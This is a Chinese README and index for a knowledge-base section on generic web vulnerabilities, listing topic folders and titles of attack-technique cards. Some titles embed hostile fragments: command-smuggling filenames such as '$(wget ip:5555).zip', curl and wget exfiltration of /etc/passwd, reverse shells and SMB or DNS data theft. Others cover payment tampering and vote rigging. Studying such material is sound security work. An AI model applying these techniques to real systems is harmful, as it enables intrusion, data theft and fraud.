# 通用 Web 漏洞

## 这层是什么

与语言无关的 Web 漏洞类型与利用技巧。

## 允许放入

- 一个具体场景/技巧的蒸馏卡片（原理、触发条件、利用步骤、PoC、检测与防御）
- 该层技术的总览、术语、前置知识、目录导航
- 经过核对的攻防思路与最小复现片段

## 不允许放入

- CVE 详情与版本清单（统一放 cve/）
- 安全资讯、招聘、活动、纯新闻
- 未提炼的原文转载、长段摘录
- 与主题无关的工具安装教程

## 子目录

- [SQL 注入](sqli/README.md) —— 注入类型、绕过、堆叠与二次注入。
- [XSS](xss/README.md) —— 反射/存储/DOM XSS、绕过与利用。
- [点击劫持](clickjacking/README.md) —— 透明 iframe 覆盖、UI Redress 与框架嵌入防御。
- [CSRF](csrf/README.md) —— CSRF 与 SameSite、Token 绕过。
- [SSRF](ssrf/README.md) —— SSRF、云元数据、协议利用与绕过。
- [XXE](xxe/README.md) —— XML 外部实体、盲 XXE、OOB 与绕过。
- [XPath 注入](xpath/README.md) —— XPath 拼接注入、认证绕过、节点遍历与盲注提取。
- [通用模板注入](ssti/README.md) —— 模板引擎识别、探测与利用。
- [LaTeX 注入](latex/README.md) —— pdflatex/mpost 文档编译注入、任意文件读取与 write18 命令执行。
- [文件上传](file-upload/README.md) —— 上传绕过、解析漏洞、竞争与二次利用。
- [通用文件包含](file-inclusion/README.md) —— 本地/远程包含、伪协议与日志包含。
- [JWT](jwt/README.md) —— 算法混淆、密钥爆破、kid/jku 注入。
- [OAuth](oauth/README.md) —— OAuth/OIDC 流程缺陷、redirect_uri 与 token 泄露。
- [HTTP 请求走私](http-smuggling/README.md) —— CL/TE、TE/TE、HTTP/2 降级与利用。
- [Web 缓存投毒](cache-poisoning/README.md) —— 缓存键、缓存欺骗与投毒链。
- [竞争条件](race-condition/README.md) —— 并发竞态、TOCTOU、限次绕过。
- [GraphQL](graphql/README.md) —— introspection、批量查询、注入与授权缺陷。
- [WebSocket](websocket/README.md) —— 跨站 WebSocket 劫持、认证与消息注入。
- [开放重定向](open-redirect/README.md) —— 重定向绕过与 OAuth/SSO 组合利用。
- [CRLF 注入](crlf/README.md) —— 响应头注入、日志注入与缓存组合。
- [CORS](cors/README.md) —— 跨域配置错误与凭证泄露。
- [认证与会话](auth/README.md) —— Cookie/Session、身份伪造、认证绕过、会话固定与权限校验缺陷。

## 场景索引

<!-- AUTO-INDEX:START -->
| 卡片 | 状态 | 置信度 | 更新时间 |
|---|---|---|---|
| [360webscan 目录白名单判定读取 $_SERVER['PHP_SELF']：在任意脚本路径后追加 /admin（PATH_INFO）命中白名单正则，整个请求跳过 WAF 检查](web-generic-360webscan-php-self-whitelist-directory-bypass.md) | verified | medium | 2026-12-20 |
| [Apache APISIX CVE-2022-24112：batch-requests 插件伪造 X-Real-IP 绕过 Admin API 限制，注册带 filter_func Lua 代码的路由 RCE](web-generic-rce-apisix-cve-2022-24112-batch-requests-filter-func.md) | verified | high | 2026-11-15 |
| [Apache RewriteRule 给用户路径拼 .html 后缀：捕获串里的 %3f 重写后还原为问号截断路径，直接读站点源码文件](web-generic-apache-rewrite-encoded-question-truncation-file-read.md) | verified | medium | 2026-12-12 |
| [Apache 正向代理开关未关（ProxyRequests On）成开放代理被滥用：access.log 出现绝对 URI 的第三方域名请求（多为 200，内网源 IP 是反向代理 WAF），修复 ProxyRequests Off + .htaccess Host 白名单 + 禁 CONNECT](web-generic-apache-open-forward-proxy-proxyrequests-abuse-relay.md) | verified | high | 2026-12-20 |
| [Aria2 JSON-RPC 未授权任意文件写入：addUri 的 dir/out 选项指定落盘路径，写 /etc/cron.d 计划任务反弹 Shell](web-generic-aria2-jsonrpc-adduri-dir-arbitrary-file-write-cron-rce.md) | verified | high | 2026-12-13 |
| [CFITSIO EFS outfile 在格式校验前复制任意文件到任意可写路径](web-generic-cfitsio-efs-outfile-arbitrary-file-copy.md) | verified | high | 2026-11-05 |
| [CFITSIO EFS root:// 输出驱动配合 Raw Data 子句外传本地文件](web-generic-cfitsio-efs-root-driver-local-file-exfiltration.md) | verified | high | 2026-11-05 |
| [CGI 目录暴露 ld-linux：把动态加载器当 CGI 执行，argv 指定任意程序与脚本](web-generic-cgi-ld-linux-interpreter-argv-arbitrary-program-execution.md) | verified | high | 2026-11-06 |
| [Chrome 扩展内容脚本 postMessage 桥未校验来源：网页伪造 1757FROM_PAGERW4G/thGetVoices 消息，背景页用受害者 Cookie 发 XHR 并 postMessage 回传 → 同源策略绕过读任意站点数据](web-generic-browser-extension-postmessage-bridge-xhr-sop-bypass.md) | verified | high | 2026-12-16 |
| [Chrome 扩展把特权 API 暴露给页面且 manifest 通配大量域名/子域（externally_connectable `*://*.example.com/*`、content_scripts matches）：任一子域过期被接管或被 XSS，即可调用扩展特权 API 窃取用户数据](web-generic-browser-extension-wildcard-subdomain-privileged-api-hijack.md) | verified | high | 2026-12-20 |
| [Chrome 扩展消息桥 origin 校验不严可绕：indexOf('.trusteddomain.com') 包含匹配被 https://a.trusteddomain.com.attacker.com 绕过，未锚定/点未转义正则被形似域绕过，任意网页可驱动扩展特权 API](web-generic-browser-extension-postmessage-origin-weak-validation-bypass.md) | verified | high | 2026-12-20 |
| [Citrix NetScaler ADC/Gateway CVE-2023-4966（Citrix Bleed）：超长 Host 头撑大 snprintf 预期长度，响应越界读泄露 NSC_AAAC 会话 Cookie](web-generic-citrix-bleed-cve-2023-4966-host-overread-session-cookie.md) | verified | high | 2026-11-13 |
| [COBOL 银行批处理换行注入：memo 注入伪造定长转账记录，从管理员巨额账户转出资金](web-generic-cobol-line-sequential-memo-newline-record-injection.md) | verified | medium | 2026-12-10 |
| [CouchDB CVE-2017-12635 + CVE-2017-12636：重复键建管理员后 query_servers 命令执行](web-generic-rce-couchdb-cve-2017-12635-12636.md) | verified | medium | 2026-11-05 |
| [CouchDB 未授权访问 5984：PUT /_config/query_servers/<name> 注册外部命令，_temp_view 指定 language 触发查询服务器执行任意系统命令](web-generic-couchdb-unauth-config-query-servers-temp-view-rce.md) | verified | high | 2026-12-22 |
| [curl_cffi impersonate 伪造浏览器 TLS/JA3 指纹绕过 Akamai 反爬：browserleaks 自检与受保护接口调用](web-generic-curl-cffi-tls-fingerprint-akamai-bypass.md) | verified | high | 2026-11-12 |
| [CVE-2021-45232 APISIX Dashboard migrate 接口鉴权缺失：未授权导入配置给 Route 注入 Lua script 触发 APISIX RCE](web-generic-apisix-dashboard-cve-2021-45232-migrate-import-script-rce.md) | verified | high | 2026-11-16 |
| [CVE-2022-25757 APISIX request-validation 重复键 JSON 解析差异：cjson.safe last-wins 与上游 first-wins 导致请求校验绕过](web-generic-apisix-cve-2022-25757-request-validation-duplicate-key-bypass.md) | verified | high | 2026-11-15 |
| [escapeshellarg / argv 列表挡不住的选项位参数注入：用户输入拼在选项位置时 --open-files-in-pager=id; 被 git grep 当作选项执行命令（gitlist 0.6.0 搜索 RCE）](web-generic-command-injection-option-position-argument-injection-git-pager.md) | verified | high | 2026-12-21 |
| [GitHub Enterprise 2.8.0–2.8.6 Rack::Session::Cookie 默认 secret 伪造 _gh_manage 会话 cookie：Marshal 反序列化 gadget 触发 RCE](web-generic-rce-ghes-rack-session-cookie-default-secret-marshal-deserialization.md) | verified | high | 2026-12-17 |
| [GitHub Enterprise Server CVE-2024-0200：repository_items rid_key 不安全反射 → restore_objects 泄露 session secret → 伪造 _gh_render Marshal cookie RCE](web-generic-rce-ghes-cve-2024-0200-unsafe-reflection-marshal-cookie-rce.md) | verified | high | 2026-11-08 |
| [GitHub Enterprise Server CVE-2024-0507：管理控制台 Actions 存储 OIDC 设置命令注入，editor 提权到 root 站点管理员](web-generic-rce-ghes-cve-2024-0507-actions-storage-oidc-command-injection.md) | verified | high | 2026-11-08 |
| [GitLab 8.x stop_impersonation 越权：普通用户改包把会话切换为 root（CVE-2016-4340）](web-generic-gitlab-cve-2016-4340-stop-impersonation-root.md) | verified | medium | 2026-11-15 |
| [GitLab Issue 附件路径遍历任意文件读取：引用 /uploads/<32位>/../../... 后移动 Issue 下载（CVE-2020-10977）](web-generic-gitlab-cve-2020-10977-issue-attachment-path-traversal-file-read.md) | verified | high | 2026-11-15 |
| [GitLab 未授权上传 DjVu 触发 ExifTool 命令注入 RCE（CVE-2021-22205）](web-generic-gitlab-cve-2021-22205-exiftool-djvu-upload-rce.md) | verified | high | 2026-11-15 |
| [GitLab 项目导入软链接 + 换行文件名任意文件覆盖：改写 /var/opt/gitlab/.ssh/authorized_keys 的 command=，用户 git push/pull 时触发后门](web-generic-gitlab-import-symlink-newline-file-overwrite-authorized-keys.md) | verified | medium | 2026-11-22 |
| [GitLab 项目导入软链接任意文件读取：VERSION/project.json 指向 /etc/passwd 借报错回显（CVE-2016-9086）](web-generic-gitlab-cve-2016-9086-import-symlink-arbitrary-file-read.md) | verified | high | 2026-11-15 |
| [GoAhead CGI 环境变量注入：LD_PRELOAD=/proc/self/fd/0 加载请求体 evil.so 反弹 shell（CVE-2017-17562），multipart 上传绕过 LD_ 过滤（CVE-2021-42342）](web-generic-rce-goahead-cgi-ld-preload-env-injection-cve-2017-17562-2021-42342.md) | verified | high | 2026-11-15 |
| [GoAhead websRedirect 超长 Host 头：scopy 失败不写栈缓冲区，302 跳转响应泄露内存](web-generic-goahead-websredirect-host-uninitialized-memory-leak.md) | verified | high | 2026-12-14 |
| [Google 表格导入恶意 CSV 触发公式注入：IMPORTXML/IMPORTFEED/IMPORTHTML/IMAGE + CONCATENATE 把同表单元格数据拼进 URL 向攻击者服务器 OOB 外带](web-generic-csv-formula-injection-google-sheets-import-oob-exfil.md) | verified | medium | 2026-12-17 |
| [Havoc C2 teamserver payload 编译参数命令注入：认证操作员把 Shell 元字符写进 Service Name，构建 Demon 时在 teamserver 上执行命令并回显](web-generic-command-injection-havoc-teamserver-payload-service-name.md) | verified | high | 2026-12-12 |
| [Host 校验绕过：端口注入、后缀匹配、重复头、绝对 URL 与覆盖头](web-generic-host-header-validation-bypass-ambiguity.md) | verified | high | 2026-11-05 |
| [HTTPOXY：请求头 Proxy 被 CGI 映射为环境变量 HTTP_PROXY，覆盖出站代理配置，劫持服务端对外请求泄露 Token 并篡改响应](web-generic-httproxy-cgi-env-http-proxy-header-hijack.md) | verified | high | 2026-12-22 |
| [iframe + location.hash 跨域数据中转：受控页把数据拼进攻击者同源代理页 URL 的 fragment，代理页读 location.hash 后经 parent.parent 回传](web-generic-iframe-location-hash-cross-origin-data-relay.md) | verified | medium | 2026-12-22 |
| [include/filename 参数命令注入：单引号+%0a 闭合命令上下文、整段 URL 编码过请求解析，另附 Windows cmd &| 分隔符与 PowerShell 单行载荷](web-generic-command-injection-include-param-quote-newline-urlencoding.md) | verified | high | 2026-11-17 |
| [InfluxDB 1.x 默认不安全：debug 接口泄露版本/配置路径/客户端 IP，query API 未认证可执行 InfluxQL](web-generic-influxdb-debug-endpoints-info-disclosure-query-api.md) | verified | medium | 2026-11-17 |
| [Ivanti Connect Secure CVE-2024-21887：totp 前缀鉴权绕过 + keys-status node_name 命令注入](web-generic-rce-ivanti-cve-2024-21887-totp-prefix-auth-bypass-command-injection.md) | verified | high | 2026-11-12 |
| [Java ProcessBuilder 把用户 options 追加到 find 命令：注入 find 的 -exec 参数执行任意系统命令](web-generic-command-injection-find-exec-argument-injection.md) | verified | high | 2026-12-14 |
| [JSON 重复键/大数解析差异：前端校验 last-wins、Go jsonparser first-wins 导致负数量与零元结算](web-generic-json-duplicate-key-big-number-parser-differential.md) | verified | high | 2026-11-08 |
| [JSONP 劫持遇 Referer 校验：攻击页 meta referrer=no-referrer 丢弃 Referer 后跨域读取会话数据](web-generic-jsonp-referer-check-meta-no-referrer-bypass.md) | verified | medium | 2026-12-14 |
| [JSONP 劫持：攻击页用 script 跨域加载带会话的 JSONP 端点，自定义回调读取用户信息或 CSRF token 后实施 CSRF](web-generic-jsonp-hijack-script-credential-read-token-theft.md) | verified | high | 2026-11-13 |
| [LibreOffice 公式注入外带本地文件：'file:///etc/passwd'#$passwd.A1 外部引用取行 + WEBSERVICE(CONCATENATE(...)) 编进 URL 发 HTTP/DNS 请求外带](web-generic-formula-injection-libreoffice-webservice-file-oob-exfil.md) | verified | medium | 2026-12-17 |
| [lykops 后台上传文件名命令注入：upload_file 以 file.name 拼落盘路径，随后 os.system('chmod ...' + this_path) 未加引号执行](web-generic-command-injection-upload-filename-chmod-os-system.md) | verified | high | 2026-11-18 |
| [Meteor Galaxy 悬空子域接管：CNAME 指向 us-east-1.galaxy-ingress.meteor.com，注册同名应用即可控制子域](web-generic-meteor-galaxy-dangling-subdomain-takeover.md) | verified | high | 2026-11-08 |
| [multipart filename 字段盲命令注入：sleep 延迟确认 → ping -c + tcpdump 看 ICMP → curl 回连 ngrok 抓请求 → curl -F shl=@/etc/passwd 上传外带文件](web-generic-command-injection-filename-blind-sleep-ping-ngrok-curl-f-exfil.md) | verified | medium | 2026-12-17 |
| [nginx 按 User-Agent 三路分流挂马：爬虫 418、移动端 200 注入外链脚本、其余 404，@ck_hijack 反代到蜘蛛池](web-generic-nginx-ua-cloaking-mobile-script-inject-spider-pool-proxy.md) | draft | medium | 2026-12-25 |
| [Nginx 缺少 location / 时 server 级 root 生效：/cats/../nginx.conf 归一化后读取 /etc/nginx 配置](web-generic-nginx-missing-root-location-config-disclosure.md) | verified | high | 2026-11-08 |
| [ngx_lua_waf 检查范围截断绕过：GET/POST 参数只查前 100 个、body 只读前 4KB，payload 放到截断点之后即放行](web-generic-waf-ngx-lua-truncated-args-body-inspection-bypass.md) | verified | high | 2026-11-16 |
| [Ollama /api/create path 参数差异化错误消息导致服务器文件存在性探测（CVE-2024-39719）](web-generic-ollama-create-path-file-existence-oracle.md) | verified | high | 2026-11-08 |
| [Ollama /api/push 路径遍历文件存在性探测：响应差异枚举服务端模型与文件路径（CVE-2024-39722）](web-generic-ollama-push-name-path-traversal-existence-probe.md) | verified | high | 2026-11-08 |
| [pandoc 文档转换格式参数注入：拼进 -f 的格式串可附带 -A <文件>，借 --include-after-body 把任意本地文件并入 HTML 输出](web-generic-pandoc-format-arg-injection-include-after-body-file-read.md) | verified | medium | 2026-12-20 |
| [Perl 两参数 open 管道注入：GET/open 文件名以 | 结尾被当命令执行，先造同名文件再 file: 读取回显](web-generic-perl-open-pipe-get-command-injection.md) | verified | high | 2026-12-13 |
| [Perl 口令校验绕过：用户可控 printf 格式串的 %n 把已打印字节数（0）写进口令变量 + == 数值比较把任意非数字串当 0](web-generic-perl-format-string-n-write-loose-compare-bypass.md) | verified | medium | 2026-12-15 |
| [Rails 3 CookieStore 的 secret_token 从公开源码仓库泄露：用泄露密钥为含 Ruby Marshal gadget 的会话数据重算 HMAC 签名，伪造 _session cookie 触发反序列化 RCE](web-generic-ruby-rails-cookie-store-leaked-secret-token-marshal-rce.md) | verified | medium | 2026-12-21 |
| [Ruby 2.x 仅依赖标准库与 RubyGems 的通用 Marshal 反序列化 gadget chain：Marshal.load 自动调用 Gem::Requirement#marshal_load → each → @specs.sort → Gem::Source::SpecificFile#<=> → Gem::StubSpecification#name → Kernel.open("|命令") 执行任意命令](web-generic-ruby-marshal-gem-requirement-stubspecificfile-kernel-open-rce.md) | verified | medium | 2026-12-20 |
| [Ruby Marshal.load 反序列化通用 gadget：ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy → ERB/Erubis @src 触发 eval](web-generic-ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce.md) | verified | high | 2026-12-17 |
| [Ruby on Rails Active Storage 不安全反序列化（CVE-2019-5420）：MessageVerifier 校验签名后 Marshal.load 传入的 :encoded_key/:encoded_token，开发模式密钥=应用名称、生产借 CVE-2019-5418 读密钥，伪造 GET /rails/active_storage/disk/ 请求 RCE](web-generic-rce-rails-activestorage-cve-2019-5420-marshal-messageverifier-deserialization.md) | verified | medium | 2026-12-15 |
| [sed 双引号替换中的命令注入：<6 字符限制下用 $HOME、短反引号命令与 bash $(<file) 读文件](web-generic-command-injection-sed-replacement-short-payload.md) | verified | high | 2026-12-13 |
| [Shellshock CGI RCE：User-Agent 等 HTTP 头映射为函数形式环境变量，bash 启动时执行尾部注入命令](web-generic-rce-shellshock-cgi-user-agent-env-function.md) | verified | high | 2026-11-09 |
| [URL authority 解析差异绕过域白名单：校验正则只把 /?# 当权限终止符而浏览器把反斜杠当斜杠，https://attacker\.trusted.com 通过 endsWith 后缀校验后 postMessage 把敏感数据发给攻击者域](web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak.md) | verified | high | 2026-12-14 |
| [URL 拼进 shell 的 curl 命令时用空格注入 curl 选项：-F myflag=@/flag 把本地文件外带，尾部保留 .jpg 过图片后缀校验](web-generic-command-injection-curl-url-option-injection-f-upload-file.md) | verified | medium | 2026-12-15 |
| [WAF 按 Host/端口限定作用域：改 Host 头端口让同一恶意请求免检直达后端](web-generic-host-header-port-waf-bypass.md) | verified | medium | 2026-11-16 |
| [Wasm 导出函数未校验数组下标导致线性内存内越界写与相邻数据篡改](web-generic-wasm-unchecked-index-linear-memory-write.md) | verified | medium | 2026-11-05 |
| [Wasm 导出线性内存中的密钥与敏感常量可被同源 JS 读取](web-generic-wasm-exported-memory-secret-read.md) | verified | high | 2026-11-05 |
| [wget 参数注入：换行绕过 URL 合法性校验，借 -e http_proxy 与 --body-file 把服务器本地文件 POST 到攻击者代理](web-generic-command-injection-wget-argument-injection-newline-body-file-exfil.md) | verified | high | 2026-11-16 |
| [window.name 跨域数据传递：受控页把数据写入 window.name，同一 iframe 导航到同源页后读取，绕过同源策略把数据带回攻击者域](web-generic-window-name-cross-origin-data-transfer.md) | verified | medium | 2026-12-22 |
| [Windows cmd 无换行写文件：>>file set/p="内容" <nul 精确拼接，避免 echo 自动换行破坏 payload](web-generic-windows-cmd-setp-no-newline-file-write.md) | verified | high | 2026-11-17 |
| [Windows CreateProcess 命令注入成因：.bat/.cmd 目标自动经 cmd.exe /c 与 \" 引号转义缺陷](web-generic-command-injection-windows-createprocess-bat-quote.md) | verified | medium | 2026-12-14 |
| [Windows 无回显命令执行借默认浏览器外带：for /F 逐行把输出拼进 URL，start 经 ShellExecute 打开浏览器请求攻击者访问日志](web-generic-command-injection-blind-exfil-start-default-browser-url.md) | verified | medium | 2026-12-20 |
| [Windows 盲命令注入 HTTP 外带：certutil -encodehex 转 hex 并 set /p 读入，PowerShell Invoke-WebRequest（或 mshta）把数据放进 URL 路径，攻击端 ncat 取 GET 路径 xxd -r -p 还原](web-generic-command-injection-blind-exfil-windows-http-invoke-webrequest.md) | verified | medium | 2026-12-20 |
| [Windows 盲命令注入用 PowerShell Ping 对象 ICMP 外带：DontFragment + Send(ASCII 命令输出)，tshark 取 data.data 后 xxd -r -p 还原](web-generic-command-injection-blind-exfil-icmp-powershell-ping.md) | verified | medium | 2026-12-20 |
| [Windows 盲命令注入用 SMB 共享外带：net use h: \\攻击者\web /user:... && copy 文件 h:\trophy.txt](web-generic-command-injection-blind-exfil-smb-net-use-copy.md) | verified | medium | 2026-12-17 |
| [XML 注入：用户输入未转义拼进 XML 文档，闭合标签注入新元素伪造管理员节点](web-generic-xml-injection-tag-closing-node-forgery.md) | verified | high | 2026-12-14 |
| [XSLT 注入 .NET msxsl:script 内嵌 C# 命令执行：EnableScript=true 时声明 urn:schemas-microsoft-com:xslt 脚本块，System.Diagnostics.Process 启动 cmd /c 并把输出回显到转换结果](web-generic-xslt-injection-msxsl-script-csharp-embedded-rce.md) | verified | high | 2026-12-22 |
| [XSLT 注入枚举解析器链：MS XSLT 的 msxsl:script 被 EnableScript=False 拦下时改走同应用的 Saxon，经 unparsed-text 读文件、clitype 环境函数枚举与 java:java.lang.Runtime 扩展执行命令 Getshell](web-generic-xslt-injection-saxon-parser-enum-rce.md) | verified | high | 2026-12-14 |
| [XSLT 注入点位于模板中部时用 xsl:include/import 借外部样式表绕过位置限制：注入 </xsl:template><xsl:include href=.../><xsl:template name="a"> 保持良构，把 DOCTYPE 实体/msxsl:script 等载荷迁到攻击者控制的外部 XSLT](web-generic-xslt-include-import-mid-template-injection-bypass.md) | verified | high | 2026-12-22 |
| [XSSI 跨站脚本包含：动态 JS 文件内嵌敏感数据，攻击页覆写 Array 原型/对象 setter/window.fetch 钩子截获并外带](web-generic-xssi-dynamic-js-sensitive-data-prototype-hook.md) | verified | high | 2026-12-14 |
| [上传 zip 模板解压命令注入：原文件名拼进 /bin/sh -c unzip 命令，文件名 $(wget ip:5555).zip 触发命令替换 RCE](web-generic-command-injection-unzip-upload-filename-dollarparen-zip.md) | verified | high | 2026-12-16 |
| [上传文件名部分可控 + 下游 os.system 拼接命令：文件名内 ; 与 ${IFS} 注入执行任意命令](web-generic-command-injection-upload-filename-os-system.md) | verified | high | 2026-11-17 |
| [上传文件路径泄露后拼接静态资源路由批量下载用户证件照](web-generic-static-upload-path-join-download-id-photo-bulk.md) | verified | high | 2026-11-08 |
| [下单表单隐藏域 ticket_price 可改：客户端单价传 0 实现 0 元购](web-generic-order-ticket-price-client-hidden-zero.md) | verified | medium | 2026-11-14 |
| [云 WAF 架构层绕过：同云同网段 VPS 内网访问目标 / 借子站 SSRF 访问目标，让攻击流量不经过 WAF 集群](web-generic-waf-cloud-architecture-non-waf-path-bypass.md) | verified | low | 2026-12-22 |
| [代码托管平台项目导入 path 参数路径遍历任意文件写入：上传的导出文件内容被复制到任意路径，覆盖 git 用户 authorized_keys 换入攻击者公钥后 SSH 登录执行命令](web-generic-project-import-path-param-traversal-authorized-keys-rce.md) | verified | medium | 2026-12-21 |
| [任务接口 name 字段经 /bin/sh 执行：黑名单替换 .()&:/ 与空格，用 ${IFS}、十进制 IP、分号与管道及 wget 管道加载绕过](web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe.md) | verified | high | 2026-11-17 |
| [出网受限的服务器端 DDE 公式利用：WEBSERVICE 摸出口（HTTP/HTTPS 不通、DNS 通）→ DDE 的 cmd 调 hostname/nslookup 打 DNS 外带 → PowerShell DNS 交互 shell；DDE 255 字符上限用链式公式 =cmd|…!A0 + cmd|…!A0 分块 echo 写 Base64 文件再 powershell -e，INFO/CELL 公式找可写目录](web-generic-spreadsheet-formula-injection-server-side-dde-egress-restricted-dns-channel.md) | verified | medium | 2026-12-21 |
| [前后端请求头解析差异绕过：obs-fold 续行在 PHP 侧成独立头、Node/Flask 侧并入前值，穿透头部关键字校验](web-generic-http-header-obs-fold-parser-differential-bypass.md) | verified | medium | 2026-12-13 |
| [前端 JS 文件里的敏感数据不因作用域而安全：同页攻击者脚本（扩展注入 script 标签/XSS）覆写 fetch、Object.prototype setter 与 Array 迭代器钩子，截获 IIFE/严格模式内的 API key](web-generic-inpage-script-builtin-hook-js-secret-interception.md) | verified | high | 2026-12-20 |
| [前端复制/右键限制绕过：DevTools 事件断点改写 isContentMenu 与 isNotPayCopy 状态恢复复制](web-generic-client-side-copy-right-click-restriction-bypass.md) | verified | high | 2026-11-14 |
| [加速乐新版反爬绕过：不模拟浏览器，用真实 Chrome 会话定时刷新保活 __jsl_clearance 并解密本地 Cookies 库供爬虫复用](web-generic-jiasule-real-browser-session-chrome-cookie-decrypt-anti-bot-bypass.md) | verified | high | 2026-11-21 |
| [双设备支付页滞留 + 取消订单返还优惠券：同一张券支付两笔订单](web-generic-payment-coupon-cancel-pending-order-reuse.md) | verified | medium | 2026-11-07 |
| [命令执行入口黑名单禁命令并过滤分号 `;`：改用 msfvenom 生成无分号单行 Python 反弹载荷（编码隐藏元字符）绕过](web-generic-command-injection-semicolon-filter-msfvenom-reverse-shell.md) | verified | medium | 2026-12-20 |
| [命令执行无回显借已知静态文件定位 Web 目录：dir /s /b 通配 *.aspx / *login.css，for /F 在每个命中路径后拼 .aspx 写 webshell，经对应 URL 访问取回显](web-generic-command-exec-known-static-file-anchor-forf-webshell-write.md) | verified | medium | 2026-12-20 |
| [命令注入后 ls 与文件名被过滤的读取路径：find / -print 枚举全盘，再用 ln -s / <webroot>/aaa 把根目录挂进 Web 根，以静态文件方式绕过注入参数关键字过滤](web-generic-command-injection-find-symlink-webroot-file-read.md) | verified | medium | 2026-12-13 |
| [命令注入字符白名单仅允许小写字母数字与 & 斜杠：用 & 拼接命令、十进制 IP 绕过点号过滤，wget 落地脚本后 bash 反弹](web-generic-command-injection-amp-decimal-ip-wget-reverse-shell.md) | verified | high | 2026-11-14 |
| [命令注入成立性判定：按语言/API 判断命令执行是否经过 shell（PHP popen→sh -c、Java execve argv、Python subprocess shell=False）](web-generic-command-injection-api-shell-semantics.md) | verified | high | 2026-12-14 |
| [命令注入盲外带：ping 参数分号注入后用反引号命令替换与 for 循环把命令输出拼进子域名，从 DNSLog（ceye.io）查询记录读回](web-generic-command-injection-ping-dnslog-token-loop-exfil.md) | verified | high | 2026-12-20 |
| [基于响应时间的 WAF 规则识别：拦截请求由 WAF 直接回包、转发请求多出后端处理耗时，按耗时阈值区分拦截/转发后探测规则盲区](web-generic-waf-timing-side-channel-rule-identification.md) | verified | medium | 2026-12-14 |
| [大文件/多行命令输出 DNS 编号分块外带：certutil -encodehex 或 xxd/base64 切块并加递增编号子域，循环 nslookup/dig 后 tcpdump 抓包 awk+sort 重组](web-generic-command-injection-blind-exfil-dns-numbered-chunks.md) | verified | medium | 2026-12-20 |
| [子域名劫持：子域 DNS 仍指向已弃用的第三方 SaaS 自定义域名（GitHub Pages 404 页），在服务上重新声明同名域名即接管子域](web-generic-subdomain-takeover-dangling-dns-saas-custom-domain-claim.md) | verified | high | 2026-12-20 |
| [存款/理财时长整数溢出：存入时长填超大整数致取出时间回绕为负（立即到期）、预计收益溢出成 -2^63 或 5.44e18 巨值，立即取出兑换目标物品](web-generic-deposit-duration-integer-overflow-negative-maturity-profit.md) | verified | medium | 2026-12-20 |
| [定界符记录字段注入：用户资料存竖线分隔文件且不过滤分隔符时，编辑邮箱注入 |admin| 伪造特权字段提权](web-generic-parameter-delimiter-record-field-injection-privilege.md) | verified | low | 2026-12-13 |
| [实名二要素验证接口无频控：前端校验改包绕过，按返回差异爆破身份证号后四位并消耗付费额度](web-generic-realname-two-factor-api-oracle-id-bruteforce.md) | verified | high | 2026-11-16 |
| [客户端提交赛跑距离参数篡改：服务端信任模拟输入直接发放 flag](web-generic-client-side-race-distance-tamper.md) | verified | high | 2026-11-06 |
| [导出 Excel/CSV 未转义昵称导致公式注入与客户端 RCE](web-generic-csv-formula-injection-export-rce.md) | verified | medium | 2026-11-05 |
| [小程序支付预下单 discount 参数客户端可控：服务端按客户端提交的折扣值扣减，压到 1 角支付成功并触发自助售货机出货](web-generic-payment-discount-parameter-client-tamper.md) | verified | high | 2026-11-20 |
| [应用导出到某电子表格应用的存储型公式注入：字段里的 IMPORTDATA(CONCAT(URL, JOIN(整表 B3:R18))) + IFERROR 吞错把整张表外带，公式随单元格变更重算形成实时数据流（管理员初始化新密码即被外带）](web-generic-formula-injection-google-sheets-export-importdata-join-oob-exfil.md) | verified | high | 2026-12-21 |
| [废弃第三方 JS 域名抢注投毒：bshare 分享插件夜间移动端强制跳转](web-generic-third-party-js-domain-takeover-night-redirect.md) | verified | medium | 2026-11-07 |
| [截图凭证不可信：篡改前端响应伪造个人中心/学习进度截图骗过人工审核](web-generic-screenshot-evidence-client-response-forgery.md) | verified | medium | 2026-11-12 |
| [打字测速服务只校验内容与 seed、信任客户端时间戳：抓取合法提交压缩时间间隔伪造 650 WPM](web-generic-client-timestamp-replay-typing-speed-bypass.md) | verified | high | 2026-11-07 |
| [批量兑换用 uint64 校验 num*5<=持有数：num=2^64/5+1 使乘积回绕为 4 通过检查，一次换得 3.68e18 个高价值物品](web-generic-uint64-multiply-wrap-quantity-check-bypass.md) | verified | high | 2026-12-20 |
| [投票凭证 token 改一位即视为新用户 + id/vid 选项号遍历：按参数维度计数导致无限刷票](web-generic-vote-token-id-parameter-tamper-enumeration.md) | verified | high | 2026-11-13 |
| [投票防重只靠客户端/UA/Cookie/IP：逐层绕过实现批量刷票](web-generic-vote-anti-replay-client-ua-cookie-ip-bypass.md) | verified | high | 2026-11-13 |
| [抽奖/比价逻辑逐项 == 比较数字：JSON 传布尔数组 [true,true,…] 让 true==每个非零数字，全中拿奖励](web-generic-json-boolean-array-loose-compare-accounting-bypass.md) | verified | high | 2026-12-13 |
| [支付金额四舍五入差异：提交 0.019 元实付 0.01、服务端按 0.02 入账](web-generic-payment-rounding-differential-recharge.md) | verified | high | 2026-11-05 |
| [支付金额篡改：支付接口信任客户端 totalAmount 且未绑定已创建订单](web-generic-payment-amount-tamper-no-order-binding.md) | verified | high | 2026-11-05 |
| [文件读取接口对拼接路径做 normpath+startswith 前缀校验，却把路径拼进 shell=True 的 cat：file 参数用分号或 $() 在路径内注入命令](web-generic-command-injection-file-path-prefix-check-shell-cat-semicolon.md) | verified | high | 2026-12-13 |
| [更新检查接口隐藏参数 update_host 拼进 shell 命令：反引号命令替换 localhos`wget …`t 反弹 shell，Turbo Intruder 参数名爆破 + DNS 回连发现](web-generic-command-injection-update-host-backtick-hidden-param.md) | verified | medium | 2026-12-16 |
| [服务器端电子表格公式注入 → DDE 命令执行 → 云元数据凭据：上传 XLS/CSV 到「转图片」的文档转换服务，服务端 Excel 实时求值公式（=SUM(1,1)→2、=NOW() 返回当前时间），=cmd|…!A1 直接执行 PowerShell（无需受害者打开文件），取 shell 后读 EC2 元数据 URL 拿实例身份](web-generic-spreadsheet-formula-injection-server-side-dde-rce-imds.md) | verified | high | 2026-12-21 |
| [服务端参数污染（SSPP）：忘记密码把 username 拼进内部 API 查询串，%26 注入 field=reset_token + %23 截断取回管理员重置令牌](web-generic-sspp-forgot-password-field-reset-token-admin-takeover.md) | verified | high | 2026-12-11 |
